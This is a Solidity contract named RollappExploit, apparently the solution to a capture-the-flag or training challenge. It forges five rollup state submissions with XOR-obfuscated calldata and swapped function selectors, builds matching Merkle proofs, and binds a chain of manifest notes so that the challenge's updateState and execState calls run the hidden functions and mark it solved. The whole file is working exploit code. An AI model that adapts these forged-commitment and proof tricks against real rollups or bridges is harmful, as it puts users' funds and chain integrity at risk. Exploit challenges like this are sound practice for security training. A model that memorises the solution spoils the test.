// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IStateStorage {
    struct State {
        address _submitter;
        address _dst;
        uint256 _blockHeight;
        bytes _data;
    }
}

interface ISequencer {
    function compressStateCommitments(IStateStorage.State memory _state) external view returns (bytes memory);
}

interface IRollApp {
    function updateState(IStateStorage.State calldata _state, bytes32[] calldata proof) external returns (bytes32);
    function execState(bytes32 _stateHash) external;
}

interface IChallenge {
    function register() external returns (uint256);
    function isSolved() external view returns (bool);
    function challenger() external view returns (address);

    function rollApp_() external view returns (address);
    function sequencer_() external view returns (address);

    function bindPrimeManifest(bytes32 note) external returns (bytes32);
    function bindCacheManifest(bytes32 note) external returns (bytes32);
    function bindArmManifest(bytes32 note) external returns (bytes32);
    function bindRevealManifest(bytes32 note) external returns (bytes32);
    function sealRouteManifest(bytes32 note) external returns (bytes32);
    function stageRouteWindow(bytes32 note) external returns (bytes32);
    function sealRouteWindow(bytes32 note) external returns (bytes32);

    function routeRollAppData(bytes32 salt) external view returns (bool);
    function primeRollAppData(bytes32 salt) external returns (bool);
    function cacheRollAppData(bytes32 salt) external returns (bool);
    function armRollAppData(bytes32 salt) external returns (bool);
    function revealRollAppData(bytes32 salt) external returns (bool);
    function recvRollAppData(bytes32 salt) external returns (bool);
}

contract RollappExploit {
    uint8 internal constant MANIFEST_PRIME_MASK = 0x01;
    uint8 internal constant MANIFEST_CACHE_MASK = 0x03;
    uint8 internal constant MANIFEST_ARM_MASK = 0x07;
    uint8 internal constant MANIFEST_REVEAL_MASK = 0x0F;
    uint8 internal constant MANIFEST_FULL_MASK = 0x1F;

    IChallenge internal challenge;
    IRollApp internal rollApp;
    ISequencer internal sequencer;

    error InvalidLearnerOrigin(address expected, address actual);
    error ChallengeBoundToOther(address expected, address actual);
    error ChallengeNotRegistered();
    error InvalidStateIndex(uint256 index);

    function execute(address challengeAddr, address learner, bool bestEffort) external returns (bool solved) {
        _loadChallenge(challengeAddr);
        _validateLearner(learner);

        bytes32[5] memory salts = _deriveSalts(learner);
        bytes32[5] memory digests = _deriveDigests(learner, salts);

        IStateStorage.State[] memory states = _buildStates(learner, salts);
        bytes32[] memory leaves = _buildLeaves(states);
        bytes32 root = _merkleRoot(leaves);

        _bindManifestAndWindow(learner, digests, root, bestEffort);

        for (uint256 i = 0; i < 5; ++i) {
            bytes32[] memory proof = _proofForLeaf(leaves, i);
            if (bestEffort) {
                try rollApp.updateState(states[i], proof) returns (bytes32 stateHash) {
                    rollApp.execState(stateHash);
                } catch {
                    bytes32 fallbackStateHash = keccak256(abi.encode(states[i]));
                    try rollApp.execState(fallbackStateHash) { } catch { }
                }
            } else {
                bytes32 stateHash = rollApp.updateState(states[i], proof);
                rollApp.execState(stateHash);
            }
        }

        solved = challenge.isSolved();
        if (!bestEffort) {
            require(solved, "exploit failed");
        }
    }

    function bindManifestAndWindow(address challengeAddr, address learner, bool bestEffort)
        external
        returns (bytes32 stateRoot)
    {
        _loadChallenge(challengeAddr);
        _validateLearner(learner);

        bytes32[5] memory salts = _deriveSalts(learner);
        bytes32[5] memory digests = _deriveDigests(learner, salts);
        IStateStorage.State[] memory states = _buildStates(learner, salts);
        bytes32[] memory leaves = _buildLeaves(states);
        stateRoot = _merkleRoot(leaves);

        _bindManifestAndWindow(learner, digests, stateRoot, bestEffort);
    }

    function executeState(address challengeAddr, address learner, uint256 index, bool bestEffort) external returns (bool) {
        if (index >= 5) revert InvalidStateIndex(index);

        _loadChallenge(challengeAddr);
        _validateLearner(learner);

        bytes32[5] memory salts = _deriveSalts(learner);
        IStateStorage.State[] memory states = _buildStates(learner, salts);
        bytes32[] memory leaves = _buildLeaves(states);
        bytes32[] memory proof = _proofForLeaf(leaves, index);

        if (bestEffort) {
            try rollApp.updateState(states[index], proof) returns (bytes32 updatedStateHash) {
                rollApp.execState(updatedStateHash);
                return true;
            } catch {
                bytes32 fallbackStateHash = keccak256(abi.encode(states[index]));
                try rollApp.execState(fallbackStateHash) {
                    return true;
                } catch {
                    return false;
                }
            }
        }

        bytes32 stateHash = rollApp.updateState(states[index], proof);
        rollApp.execState(stateHash);
        return true;
    }

    function _loadChallenge(address challengeAddr) internal {
        challenge = IChallenge(challengeAddr);
        rollApp = IRollApp(challenge.rollApp_());
        sequencer = ISequencer(challenge.sequencer_());
    }

    function _validateLearner(address learner) internal view {
        if (tx.origin != learner) revert InvalidLearnerOrigin(learner, tx.origin);
        address currentChallenger = challenge.challenger();
        if (currentChallenger == address(0)) revert ChallengeNotRegistered();
        if (currentChallenger != learner) revert ChallengeBoundToOther(learner, currentChallenger);
    }

    function _bindManifestAndWindow(address learner, bytes32[5] memory digests, bytes32 stateRoot, bool bestEffort)
        internal
    {
        bytes32 primeSalt = _derivePrimeSalt(learner);
        bytes32 primeNote = keccak256(
            abi.encodePacked("rollapp-manifest-prime", block.chainid, address(challenge), learner, primeSalt, digests[0])
        );
        bytes32 primeAnchor = _manifestAnchor(learner, bytes32(0), 0, MANIFEST_PRIME_MASK, primeNote, digests[0]);

        bytes32 cacheNote = keccak256(
            abi.encodePacked("rollapp-manifest-cache", block.chainid, address(challenge), learner, primeAnchor, digests[1])
        );
        bytes32 cacheAnchor = _manifestAnchor(
            learner, primeAnchor, MANIFEST_PRIME_MASK, MANIFEST_CACHE_MASK, cacheNote, digests[1]
        );

        bytes32 armNote = keccak256(
            abi.encodePacked("rollapp-manifest-arm", block.chainid, address(challenge), learner, cacheAnchor, digests[2])
        );
        bytes32 armAnchor =
            _manifestAnchor(learner, cacheAnchor, MANIFEST_CACHE_MASK, MANIFEST_ARM_MASK, armNote, digests[2]);

        bytes32 revealNote = keccak256(
            abi.encodePacked("rollapp-manifest-reveal", block.chainid, address(challenge), learner, armAnchor, digests[3])
        );
        bytes32 revealAnchor =
            _manifestAnchor(learner, armAnchor, MANIFEST_ARM_MASK, MANIFEST_REVEAL_MASK, revealNote, digests[3]);

        bytes32 solveNote = keccak256(
            abi.encodePacked("rollapp-manifest-solve", block.chainid, address(challenge), learner, revealAnchor, digests[4])
        );
        bytes32 finalManifestAnchor =
            _manifestAnchor(learner, revealAnchor, MANIFEST_REVEAL_MASK, MANIFEST_FULL_MASK, solveNote, digests[4]);

        bytes32 stageNote = keccak256(
            abi.encodePacked(
                "rollapp-route-window-stage-note",
                block.chainid,
                address(challenge),
                learner,
                finalManifestAnchor,
                stateRoot,
                challenge.rollApp_(),
                challenge.sequencer_()
            )
        );

        bytes32 stageDigest = keccak256(
            abi.encodePacked(
                "rollapp-route-window-stage",
                block.chainid,
                address(challenge),
                learner,
                finalManifestAnchor,
                stateRoot,
                stageNote
            )
        );

        bytes32 sealNote = keccak256(
            abi.encodePacked(
                "rollapp-route-window-seal-note",
                block.chainid,
                address(challenge),
                learner,
                stageDigest,
                digests[4],
                stateRoot
            )
        );

        if (bestEffort) {
            _tryCall(abi.encodeCall(IChallenge.bindPrimeManifest, (primeNote)));
            _tryCall(abi.encodeCall(IChallenge.bindCacheManifest, (cacheNote)));
            _tryCall(abi.encodeCall(IChallenge.bindArmManifest, (armNote)));
            _tryCall(abi.encodeCall(IChallenge.bindRevealManifest, (revealNote)));
            _tryCall(abi.encodeCall(IChallenge.sealRouteManifest, (solveNote)));
            _tryCall(abi.encodeCall(IChallenge.stageRouteWindow, (stageNote)));
            _tryCall(abi.encodeCall(IChallenge.sealRouteWindow, (sealNote)));
            return;
        }

        challenge.bindPrimeManifest(primeNote);
        challenge.bindCacheManifest(cacheNote);
        challenge.bindArmManifest(armNote);
        challenge.bindRevealManifest(revealNote);
        challenge.sealRouteManifest(solveNote);
        challenge.stageRouteWindow(stageNote);
        challenge.sealRouteWindow(sealNote);
    }

    function _tryCall(bytes memory callData) internal {
        (bool ok,) = address(challenge).call(callData);
        ok;
    }

    function _buildStates(address learner, bytes32[5] memory salts)
        internal
        view
        returns (IStateStorage.State[] memory states)
    {
        states = new IStateStorage.State[](5);

        bytes4[5] memory selectors = [
            IChallenge.primeRollAppData.selector,
            IChallenge.cacheRollAppData.selector,
            IChallenge.armRollAppData.selector,
            IChallenge.revealRollAppData.selector,
            IChallenge.recvRollAppData.selector
        ];

        for (uint256 i = 0; i < 5; ++i) {
            bytes memory executedData = abi.encodeCall(IChallenge.routeRollAppData, (salts[i]));
            bytes memory rawData = _invertFormattedData(executedData);
            rawData = _swapSelector(rawData, selectors[i]);

            states[i] = IStateStorage.State({
                _submitter: learner,
                _dst: address(challenge),
                _blockHeight: i,
                _data: rawData
            });
        }
    }

    function _buildLeaves(IStateStorage.State[] memory states) internal view returns (bytes32[] memory leaves) {
        leaves = new bytes32[](states.length);
        for (uint256 i = 0; i < states.length; ++i) {
            leaves[i] = keccak256(abi.encodePacked(sequencer.compressStateCommitments(states[i])));
        }
    }

    function _deriveSalts(address learner) internal view returns (bytes32[5] memory salts) {
        salts[0] = _derivePrimeSalt(learner);

        bytes32 primeDigest =
            keccak256(abi.encodePacked("rollapp-prime-digest", salts[0], block.chainid, address(challenge), learner));
        salts[1] = keccak256(abi.encodePacked("rollapp-cache", block.chainid, address(challenge), primeDigest, learner));

        bytes32 cacheDigest = keccak256(
            abi.encodePacked("rollapp-cache-digest", salts[1], primeDigest, block.chainid, address(challenge), learner)
        );
        salts[2] = keccak256(
            abi.encodePacked("rollapp-arm", block.chainid, address(challenge), challenge.rollApp_(), cacheDigest, learner)
        );

        bytes32 armDigest = keccak256(
            abi.encodePacked("rollapp-arm-digest", salts[2], cacheDigest, address(challenge), challenge.rollApp_(), learner)
        );
        salts[3] = keccak256(
            abi.encodePacked("rollapp-reveal", block.chainid, address(challenge), challenge.sequencer_(), armDigest, learner)
        );

        bytes32 revealDigest = keccak256(
            abi.encodePacked("rollapp-reveal-digest", salts[3], armDigest, address(challenge), challenge.sequencer_(), learner)
        );
        salts[4] = keccak256(
            abi.encodePacked("rollapp-solve", block.chainid, address(challenge), challenge.rollApp_(), revealDigest, learner)
        );
    }

    function _derivePrimeSalt(address learner) internal view returns (bytes32) {
        return keccak256(abi.encodePacked("rollapp-prime", block.chainid, address(challenge), learner));
    }

    function _deriveDigests(address learner, bytes32[5] memory salts) internal view returns (bytes32[5] memory digests) {
        digests[0] =
            keccak256(abi.encodePacked("rollapp-prime-digest", salts[0], block.chainid, address(challenge), learner));
        digests[1] =
            keccak256(abi.encodePacked("rollapp-cache-digest", salts[1], digests[0], block.chainid, address(challenge), learner));
        digests[2] =
            keccak256(abi.encodePacked("rollapp-arm-digest", salts[2], digests[1], address(challenge), challenge.rollApp_(), learner));
        digests[3] = keccak256(
            abi.encodePacked("rollapp-reveal-digest", salts[3], digests[2], address(challenge), challenge.sequencer_(), learner)
        );
        digests[4] =
            keccak256(abi.encodePacked("rollapp-solve-digest", salts[4], digests[3], address(challenge), challenge.rollApp_(), learner));
    }

    function _manifestAnchor(
        address learner,
        bytes32 previousAnchor,
        uint8 requiredMask,
        uint8 nextMask,
        bytes32 note,
        bytes32 routeDigest
    ) internal view returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                "rollapp-manifest-anchor",
                block.chainid,
                address(challenge),
                learner,
                requiredMask,
                nextMask,
                previousAnchor,
                note,
                routeDigest
            )
        );
    }

    function _invertFormattedData(bytes memory executedData) internal pure returns (bytes memory rawData) {
        rawData = bytes.concat(executedData);
        for (uint256 i = 4; i < rawData.length; ++i) {
            rawData[i] = bytes1(uint8(rawData[i]) ^ uint8(i));
        }
    }

    function _swapSelector(bytes memory data, bytes4 selector) internal pure returns (bytes memory updated) {
        updated = data;
        updated[0] = selector[0];
        updated[1] = selector[1];
        updated[2] = selector[2];
        updated[3] = selector[3];
    }

    function _merkleRoot(bytes32[] memory leaves) internal pure returns (bytes32) {
        bytes32[] memory level = leaves;
        while (level.length > 1) {
            level = _hashLevel(level);
        }
        return level[0];
    }

    function _proofForLeaf(bytes32[] memory leaves, uint256 targetIndex)
        internal
        pure
        returns (bytes32[] memory proof)
    {
        uint256 depth = _treeDepth(leaves.length);
        proof = new bytes32[](depth);

        bytes32[] memory level = leaves;
        uint256 idx = targetIndex;
        uint256 p = 0;

        while (level.length > 1) {
            uint256 len = level.length;

            if (idx % 2 == 0) {
                proof[p] = (idx + 1 < len) ? level[idx + 1] : bytes32(0);
            } else {
                proof[p] = level[idx - 1];
            }
            p++;

            level = _hashLevel(level);
            idx /= 2;
        }
    }

    function _treeDepth(uint256 n) internal pure returns (uint256 d) {
        while (n > 1) {
            n = (n + 1) / 2;
            d++;
        }
    }

    function _hashLevel(bytes32[] memory level) internal pure returns (bytes32[] memory next) {
        uint256 len = level.length;
        uint256 nextLen = (len + 1) / 2;
        next = new bytes32[](nextLen);

        uint256 j = 0;
        for (uint256 i = 0; i + 1 < len; i += 2) {
            next[j++] = _hashPair(level[i], level[i + 1]);
        }

        if (len % 2 == 1) {
            next[nextLen - 1] = _hashPair(level[len - 1], bytes32(0));
        }
    }

    function _hashPair(bytes32 left, bytes32 right) internal pure returns (bytes32) {
        return uint256(left) < uint256(right) ? keccak256(abi.encodePacked(left, right)) : keccak256(abi.encodePacked(right, left));
    }
}
